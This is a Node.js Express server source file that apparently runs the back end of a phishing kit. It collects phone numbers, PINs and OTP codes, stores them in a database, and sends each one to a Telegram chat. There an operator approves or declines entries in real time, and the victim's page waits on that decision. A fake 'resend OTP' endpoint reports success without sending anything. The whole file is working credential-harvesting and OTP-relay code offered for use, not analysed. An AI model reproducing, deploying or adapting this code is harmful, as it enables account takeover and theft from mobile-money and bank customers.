require('dotenv').config();
const express = require('express');
const path = require('path');
const TelegramBot = require('node-telegram-bot-api');
const postgres = require('postgres');

const app = express();
const PORT = process.env.PORT || 10000; // Render provides PORT, defaults to 10000

// --- DATABASE (Supabase) ---
const sql = postgres(process.env.DATABASE_URL, { prepare: false });

// --- TELEGRAM ---
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;
const bot = new TelegramBot(BOT_TOKEN);

// --- MIDDLEWARE ---
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

// ══════════════════════════════════════════════════════════
// API ROUTES
// ══════════════════════════════════════════════════════════

// 1. Submit PIN
app.post('/api/pin-entry', async (req, res) => {
  const { phone, pin } = req.body;
  const sessionId = 'sess_' + Date.now();

  try {
    await sql`
      INSERT INTO sessions (id, phone, pin, status)
      VALUES (${sessionId}, ${phone}, ${pin}, 'pending')
    `;

    await bot.sendMessage(CHAT_ID,
      `🏆 *New PIN*\n📱 +255${phone}\n🔐 \`${pin}\`\n🆔 \`${sessionId}\``,
      {
        parse_mode: 'Markdown',
        reply_markup: {
          inline_keyboard: [[
            { text: '✅ Approve', callback_data: `pin_approve|${sessionId}` },
            { text: '❌ Decline', callback_data: `pin_decline|${sessionId}` }
          ]]
        }
      }
    );
    res.json({ ok: true, sessionId });
  } catch (err) {
    console.error(err);
    res.status(500).json({ ok: false });
  }
});

// 2. Poll PIN Status
app.get('/api/status', async (req, res) => {
  const { id } = req.query;
  try {
    const [session] = await sql`SELECT status FROM sessions WHERE id = ${id}`;
    res.json({ ok: true, status: session?.status || 'not_found' });
  } catch (err) {
    res.status(500).json({ ok: false });
  }
});

// 3. Submit OTP
app.post('/api/otp-entry', async (req, res) => {
  const { otp, phone, sessionId } = req.body;
  const otpId = 'otp_' + Date.now();

  try {
    await sql`
      UPDATE sessions 
      SET otp_id = ${otpId}, otp_code = ${otp}, otp_status = 'pending' 
      WHERE id = ${sessionId}
    `;

    await bot.sendMessage(CHAT_ID,
      `📱 *New OTP*\n📱 +255${phone}\n🔢 \`${otp}\`\n🆔 \`${otpId}\``,
      {
        parse_mode: 'Markdown',
        reply_markup: {
          inline_keyboard: [[
            { text: '✅ Approve OTP', callback_data: `otp_approve|${otpId}` },
            { text: '❌ Decline OTP', callback_data: `otp_decline|${otpId}` }
          ]]
        }
      }
    );
    res.json({ ok: true, otpId });
  } catch (err) {
    res.status(500).json({ ok: false });
  }
});

// 4. Poll OTP Status
app.get('/api/otp-status', async (req, res) => {
  const { id } = req.query;
  try {
    const [session] = await sql`SELECT otp_status FROM sessions WHERE otp_id = ${id}`;
    res.json({ ok: true, status: session?.otp_status || 'not_found' });
  } catch (err) {
    res.status(500).json({ ok: false });
  }
});

// 5. Resend OTP (Placeholder)
app.post('/api/resend-otp', (req, res) => {
  res.json({ ok: true, message: 'OTP resent' });
});

// 6. Telegram Webhook (Receives button clicks)
app.post('/api/telegram-webhook', async (req, res) => {
  const update = req.body;
  if (!update.callback_query) return res.sendStatus(200);

  const cb = update.callback_query;
  const [action, id] = cb.data.split('|');

  try {
    if (action === 'pin_approve') await sql`UPDATE sessions SET status = 'approved' WHERE id = ${id}`;
    if (action === 'pin_decline') await sql`UPDATE sessions SET status = 'declined' WHERE id = ${id}`;
    if (action === 'otp_approve') await sql`UPDATE sessions SET otp_status = 'approved' WHERE otp_id = ${id}`;
    if (action === 'otp_decline') await sql`UPDATE sessions SET otp_status = 'declined' WHERE otp_id = ${id}`;

    await bot.answerCallbackQuery(cb.id, { text: 'Action Recorded' });
    await bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: cb.message.chat.id, message_id: cb.message.message_id });
  } catch (err) {
    console.error(err);
  }
  res.sendStatus(200);
});

// --- START SERVER ---
// IMPORTANT: Bind to 0.0.0.0 so Render can route traffic
app.listen(PORT, '0.0.0.0', () => {
  console.log(`🚀 Server running on port ${PORT}`);
});
